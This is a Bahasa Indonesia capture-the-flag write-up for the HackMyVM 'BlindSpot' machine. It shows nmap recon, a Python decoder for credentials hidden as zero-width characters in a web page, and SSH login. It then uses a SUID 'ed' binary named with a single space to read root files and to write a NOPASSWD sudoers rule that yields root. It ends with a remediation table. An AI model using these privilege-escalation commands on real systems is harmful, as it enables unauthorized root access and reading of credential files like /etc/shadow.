# HackMyVM: BlindSpot Write-up (Bahasa Indonesia)

| Kolom | Nilai |
| --- | --- |
| Platform | HackMyVM |
| Mesin | BlindSpot |
| Kesulitan | Easy |
| Layanan | `22/tcp` OpenSSH 10.3, `80/tcp` Werkzeug 3.1.8 + Python 3.14.3 |
| Kerentanan | SUID `ed` di `/usr/bin/ ` (CWE-269, CWE-732), tanpa CVE |
| Tanggal | 2026-12-01 |

Port 80 ngasih halaman 616 byte, tapi teks yang kelihatan cuma 16 byte. Sisa 200 karakter itu zero-width, dan kalau di-decode hasilnya `flag{1nv151b13:invisible}`. Pecah di titik dua, jadi deh kredensial SSH: user `1nv151b13`, password `invisible`. Flag user ada di `~/user.txt`. Buat root, `find / -perm -4000` nampilin file yang namanya cuma satu spasi. Itu GNU `ed` dengan bit SUID, dan `ed` tetap jalan sebagai root buat urusan file walaupun turun jadi user biasa pas bikin shell `!sh`. Satu perintah `p` cukup buat baca `/root/root.txt`.

Mesin ini gak punya CVE. Dua-duanya kesalahan konfigurasi: secret yang dikirim di body HTTP, dan bit SUID yang ketinggalan di text editor.

```mermaid
flowchart LR
    A["80/tcp<br/>Flask / Werkzeug"] -->|"200 karakter zero-width"| B["1nv151b13 : invisible"]
    B -->|"ssh"| C["user.txt"]
    C -->|"SUID ed nama spasi"| D["baca /root/root.txt"]
    D --> E["flag root"]
```

## 1. Recon

Perintah pertama itu scan TCP penuh, soalnya nebak-nebak "pasti cuma 22 dan 80" itu cara paling gampang buat kelewat port:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nmap -sT -Pn -p- --min-rate 3000 -T4 --open 192.168.1.14
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.3 (protocol 2.0)
80/tcp open  http    Werkzeug/3.1.8 Python/3.14.3
```

Tiap flag ada gunanya. `-p-` nyisir semua 65535 port, `--open` nyembunyiin port tertutup biar daftarnya kebaca, `--min-rate 3000` bikin cepat, dan `-Pn` matiin host discovery. Yang terakhir itu penting kalau nyerang dari Windows: nmap bakal bilang "host seems down" padahal `ping` dibales, dan tanpa `-Pn` hasilnya kosong. `-sT` dipakai karena Windows gak bisa SYN scan tanpa admin; di Kali, `sudo nmap -sS -Pn -p- --min-rate 3000 192.168.1.14` ngasih hasil sama tapi lebih cepat.

Cuma dua port yang jawab. 22 butuh kredensial yang belum kita punya, jadi web jadi pintu masuk. Versinya `Werkzeug/3.1.8`, itu server development Flask. App Flask kecil biasanya cuma punya satu dua route, jadi halaman itu sendiri lebih menarik daripada langsung brute force direktori.

## 2. Flag yang gak kelihatan

Mulai dari apa yang dikasih halaman. `-s` ngeheningin progress meter curl, dan `head -c 60` motong setelah 60 byte biar terminal gak penuh karakter aneh:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | head -c 60
Flag is not here
```

<img src="web-zero-width.png" alt="Browser di 192.168.1.14 yang cuma menampilkan teks Flag is not here" width="100%">

Teks yang kelihatan cuma 16 byte. Sekarang hitung yang beneran dikirim server:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | wc -c
616
```

616 lawan 16, selisihnya 600 byte. Biar yakin selisih itu bukan markup, bandingin sama path yang gak ada, lalu lihat header-nya:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/nope | wc -c
207

┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -D - -o /dev/null http://192.168.1.14/
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.14.3
Content-Type: text/html; charset=utf-8
Content-Length: 616
Connection: close
```

`-D -` nulis header ke stdout dan `-o /dev/null` buang body-nya, jadi yang tampil cuma header. Kalau jalan dari Windows, ganti jadi `-o NUL`; curl.exe nganggep `/dev/null` sebagai `D:\dev\null` dan gagal dengan write error.

Halaman 404 cuma 207 byte, jadi "not found" biasa gak mungkin nyampe 616. Kelebihan byte di `/` itu karakter yang makan tempat tapi gak kelihatan: `U+200B` (zero width space) buat bit 0, `U+200D` (zero width joiner) buat bit 1, dan 200 karakter makan 600 byte di UTF-8. Itu 25 byte teks tersembunyi, jadi ini steganografi, bukan enkripsi. Gak butuh key, satu loop sudah cukup:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.14/ | python3 -c "import sys;d=sys.stdin.read();b=''.join('1' if c=='\u200d' else '0' for c in d if c in '\u200b\u200d');print(''.join(chr(int(b[i:i+8],2)) for i in range(0,len(b)-7,8)))"
flag{1nv151b13:invisible}
```

Python-nya baca seluruh body, simpan dua karakter zero-width itu aja, ubah `U+200D` jadi 1 dan `U+200B` jadi 0, potong string bit tiap delapan, lalu cetak tiap potongan sebagai karakter.

String ini petunjuk, bukan target: titik duanya mecah jadi user `1nv151b13` dan password `invisible`. File flag aslinya nyetak `--- Objective Secured ---`.

## 3. SSH sebagai 1nv151b13

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ ssh 1nv151b13@192.168.1.14
1nv151b13@192.168.1.14's password:

1nv151b13@BlindSpot:~$ id
uid=1000(1nv151b13) gid=1000(1nv151b13) groups=1000(1nv151b13)

1nv151b13@BlindSpot:~$ ls -la ~
-rw-r--r--    1 root     1nv151b13        44 user.txt

1nv151b13@BlindSpot:~$ cat user.txt
--- Objective Secured ---
```

`id` nunjukin cuma satu grup dan gak ada grup sudo, jadi jalur cepat itu ketutup sebelum dicoba. `user.txt` punya root tapi bisa dibaca grup `1nv151b13`, jadi akun dari petunjuk web bisa ambil flag user tanpa privesc.

## 4. Enumerasi lokal

Cek paling murah dulu: apa akun ini boleh pinjam root?

```bash
1nv151b13@BlindSpot:~$ echo invisible | sudo -S -l
[sudo] password for 1nv151b13: Sorry, user 1nv151b13 may not run sudo on BlindSpot.

1nv151b13@BlindSpot:~$ uname -a
Linux BlindSpot 7.0.8-0-stable #1-Alpine SMP PREEMPT_DYNAMIC 2026-05-16 x86_64 Linux
```

Alpine, dan `sudo` nolak akun ini walaupun passwordnya dikasih. Berikutnya file yang bisa kita tulis dan binary yang bawa privilege. Ada tiga kandidat, dan ketiganya mentok:

```bash
1nv151b13@BlindSpot:~$ ls -la /opt
-rwxrwxrwx    1 root     root           403 May 17  2026 app.py

1nv151b13@BlindSpot:~$ grep command_user /etc/init.d/1nv151b13-app
command_user="1nv151b13:1nv151b13"
```

`/opt/app.py` bisa ditulis siapa saja, tapi service OpenRC jalanin itu sebagai `1nv151b13`. Ngedit app-nya cuma ngasih eksekusi kode sebagai user yang emang udah kita punya, jadi bukan privesc.

```bash
1nv151b13@BlindSpot:~$ ls -la /bin/bbsuid
---s--x--x    1 root     root         14224 Jan 10  2026 /bin/bbsuid

1nv151b13@BlindSpot:~$ /bin/bbsuid --install
bbsuid: Only root can install symlinks
```

`bbsuid` SUID root dan gak bisa dibaca, jadi kelihatan menjanjikan. Ternyata dia ngecek real uid, bukan effective uid, dan real uid kita tetap user biasa, jadi ditolak.

```bash
1nv151b13@BlindSpot:~$ getcap -r / 2>/dev/null
/usr/bin/python3.14 cap_net_bind_service=ep
```

`getcap` cuma nemu satu capability, dan itu cuma izin bind port di bawah 1024, yang toh udah dipakai app-nya.

## 5. SUID ed yang namanya spasi

Karena sudo, service yang bisa ditulis, dan capability udah ketutup, langkah berikutnya daftar setuid:

```bash
1nv151b13@BlindSpot:~$ find / -xdev -perm -4000 -type f 2>/dev/null
/bin/umount
/bin/bbsuid
/bin/mount
/usr/bin/
/usr/bin/expiry
/usr/bin/chsh
/usr/bin/chage
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/chfn
```

`-perm -4000` nyari bit setuid, `-type f` ngelewatin direktori, `-xdev` tetap di filesystem root, dan `2>/dev/null` nyembunyiin error izin dari direktori yang gak bisa dibaca. Sebagian besar daftar itu bawaan Alpine: `mount`, `umount`, `passwd`, `sudo`, dan kawan-kawannya memang SUID sejak awal.

Yang harus dihentikan cuma baris `/usr/bin/`. `find` nyetak path sebagai direktori plus nama, dan nama file ini satu spasi, jadi path-nya berhenti di spasi yang gak kelihatan. Cetak pakai escape biar kelihatan:

```bash
1nv151b13@BlindSpot:~$ find / -xdev -perm -4000 -type f -print0 2>/dev/null | xargs -0 -n1 printf '%q\n' | grep 'usr/bin'
/usr/bin/\ 
/usr/bin/expiry
...
```

`-print0` misahin hasil pakai byte NUL, bukan newline, `xargs -0` baca pemisah itu, dan `printf '%q'` nyetak nama dalam bentuk shell-quoted. Spasinya muncul sebagai `\ `.

Hasil escape cuma buktiin entri spasi itu ada. Python bisa daftar isi direktori dan nunjukin semua nama aneh sekaligus:

```bash
1nv151b13@BlindSpot:~$ /usr/bin/python3 -c "import os;print([(repr(n),oct(os.stat('/usr/bin/'+n).st_mode)) for n in os.listdir('/usr/bin') if n.strip()=='' or any(ord(x)>126 for x in n)])"
[("' '", '0o104755'), ("' \\u2063'", '0o100755')]
```

Dua nama aneh, dua mode beda. Yang isinya spasi murni `4755`, SUID dan milik root. Yang kedua spasi plus invisible separator, `0755`, dan gak ngasih apa-apa. Decoy itulah alasan cek mode dulu sebelum jalanin apa pun. Bungkus path-nya pakai kutip tunggal biar spasinya dipertahankan shell:

```bash
1nv151b13@BlindSpot:~$ stat '/usr/bin/ '
File: /usr/bin/
Size: 51504       Blocks: 104        IO Block: 4096   regular file
Access: (4755/-rwsr-xr-x)  Uid: (    0/root)  Gid: (    0/root)
...
```

Berikutnya kenali binary-nya. File-nya bisa dibaca, jadi `strings` jalan:

```bash
1nv151b13@BlindSpot:~$ strings '/usr/bin/ ' | grep -iE 'usage|ed is'
Usage: %s [options] [[+line] file]
Ed is the standard text editor.
```

Itu GNU `ed`, editor baris. Editor itu kombinasi buruk buat SUID, karena kerjaannya ya buka dan tulis file.

Jalan yang paling keliatan itu shell escape, jadi coba itu dulu. `printf` ngalirin dua perintah lewat pipe: `!id` jalanin perintah shell dari dalam `ed`, dan `q` keluar:

```bash
1nv151b13@BlindSpot:~$ printf '!id\nq\n' | '/usr/bin/ ' 2>&1
uid=1000(1nv151b13) gid=1000(1nv151b13) groups=1000(1nv151b13)
```

Hasilnya `uid=1000`, jadi `ed` nurunin effective uid sebelum bikin shell. Di build ini shell escape mentok. Operasi file beda jalur, dan di situ effective uid tetap 0:

```bash
1nv151b13@BlindSpot:~$ printf 'p\nq\n' | '/usr/bin/ ' /root/root.txt
44
--- Objective Secured ---
```

`ed file` nyetak jumlah byte saat buka file, itu angka `44`, dan `p` nyetak baris sekarang. Bacaan itu flag root. Trik sama berlaku buat `/etc/shadow`, karena `ed` buka file-nya sebagai root.

Nulis juga pakai jalur yang sama. Di `ed`, `a` mulai nambah baris, teksnya menyusul, satu titik `.` nutup input, `w` nulis, dan `q` keluar. `/etc/sudoers` nge-include `/etc/sudoers.d`, jadi satu file di sana cukup:

```bash
1nv151b13@BlindSpot:~$ printf 'a\n1nv151b13 ALL=(ALL) NOPASSWD: ALL\n.\nw\nq\n' | '/usr/bin/ ' /etc/sudoers.d/99-pwn
1nv151b13@BlindSpot:~$ sudo -S id <<< invisible
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
```

`sudo -S` baca password dari standard input, itu sebabnya password-nya dialirin lewat pipe, bukan diketik di prompt. Hapus `/etc/sudoers.d/99-pwn` setelah selesai biar mesinnya balik ke kondisi awal.

## 6. Flags

| Flag | Path | Catatan |
| --- | --- | --- |
| User | `/home/1nv151b13/user.txt` | `-rw-r----- root 1nv151b13`, jadi kredensial web udah cukup buat baca |
| Root | `/root/root.txt` | cuma root, dibaca lewat SUID `ed` |

## 7. Apa yang salah, dan cara memperbaikinya

| # | Temuan | Dampak | Perbaikan |
| --- | --- | --- | --- |
| 1 | Data autentikasi disembunyiin di body pakai karakter zero-width | Siapa pun yang punya `curl` dan decoder lima baris dapet password SSH | Steganografi bukan kontrol akses. Jangan pernah taruh kredensial atau flag di body respons |
| 2 | GNU `ed` disalin ke `/usr/bin/ ` dengan mode `4755` | Read dan write sebagai root, termasuk `/etc/shadow` dan `/etc/sudoers.d` | `chmod u-s` binary-nya. Editor gak pernah butuh SUID |
| 3 | Audit SUID ngelewatin copy yang namanya spasi | Namanya ilang di output `ls` dan di baris `find` biasa | Audit pakai `find -print0` plus `printf '%q'`, dan bandingin sama database paket |
| 4 | String yang sama jadi flag web sekaligus password SSH | Satu langkah decode langsung ngasih akun valid | Pisahin secret per layanan, dan rotasi |
| 5 | `/opt/app.py` mode `0777` dan dijalanin service | Siapa pun yang udah masuk box bisa ngubah isi halaman | `chmod 644` dan biarin app-nya milik root |
| 6 | `/bin/bbsuid` dikirim sebagai binary SUID mode `0111` dengan installer khusus root | Nambah bagian yang bisa diserang tanpa perlu | Hapus helper SUID bikinan sendiri, atau biarin readable dan diaudit |

Mesin ini jatuh gara-gara dua kesalahan kecil: secret yang dikirim di dalam respons HTTP, dan bit SUID yang ketinggalan di text editor dengan nama yang gak ada yang baca.
